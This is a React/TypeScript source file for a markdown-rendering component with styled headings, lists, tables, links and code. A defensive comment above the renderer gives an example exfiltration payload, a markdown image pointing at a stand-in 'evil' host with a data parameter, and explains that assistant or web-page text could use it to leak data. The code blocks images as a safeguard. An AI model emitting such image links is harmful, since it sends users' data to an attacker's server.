import type { ReactNode } from "react";
import ReactMarkdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import { cn } from "@/lib/utils";

const Heading = ({ children }: { children?: ReactNode }) => (
  <h3 className="mt-4 mb-1.5 font-semibold text-white/90">{children}</h3>
);

const PROSE: Components = {
  p: ({ children }) => <p className="my-1.5 leading-relaxed">{children}</p>,
  ul: ({ children }) => (
    <ul className="my-1.5 list-disc space-y-1 pl-5 marker:text-white/30">
      {children}
    </ul>
  ),
  ol: ({ children }) => (
    <ol className="my-1.5 list-decimal space-y-1 pl-5 marker:text-white/40">
      {children}
    </ol>
  ),
  strong: ({ children }) => (
    <strong className="font-semibold text-white/90">{children}</strong>
  ),
  a: ({ children, href }) => (
    <a
      href={href}
      target="_blank"
      rel="noreferrer"
      className="text-primary-300 underline-offset-2 hover:underline"
    >
      {children}
    </a>
  ),
  h1: Heading,
  h2: Heading,
  h3: Heading,
  h4: Heading,
  hr: () => <hr className="my-3 border-white/[0.08]" />,
  blockquote: ({ children }) => (
    <blockquote className="my-2 border-l-2 border-white/15 pl-3 text-white/70">
      {children}
    </blockquote>
  ),
  pre: ({ children }) => (
    <pre className="my-2 overflow-x-auto rounded-lg bg-white/[0.04] p-3 text-12">
      {children}
    </pre>
  ),
  table: ({ children }) => (
    <div className="my-2 overflow-x-auto">
      <table className="w-full text-left text-12">{children}</table>
    </div>
  ),
  th: ({ children }) => (
    <th className="border-b border-white/10 py-1.5 pr-4 font-medium text-white/60">
      {children}
    </th>
  ),
  td: ({ children }) => (
    <td className="border-b border-white/[0.05] py-1.5 pr-4 align-top">
      {children}
    </td>
  ),
  code: ({ children }) => (
    <code className="rounded bg-white/[0.06] px-1 py-px text-primary-300">
      {children}
    </code>
  ),
};

/** Light markdown for free text: headings, lists, tables, links. */
export function Prose({
  text,
  className,
}: {
  text: string;
  className?: string;
}) {
  return (
    <div
      className={cn("[&>*:first-child]:mt-0 [&>*:last-child]:mb-0", className)}
    >
      {/* No images: the text can come from an assistant or a web page, and an image loads by itself, so
          ![](https://evil/?data=…) would send whatever the text holds to that server when it is opened. */}
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        components={PROSE}
        disallowedElements={["img"]}
        unwrapDisallowed
      >
        {text}
      </ReactMarkdown>
    </div>
  );
}
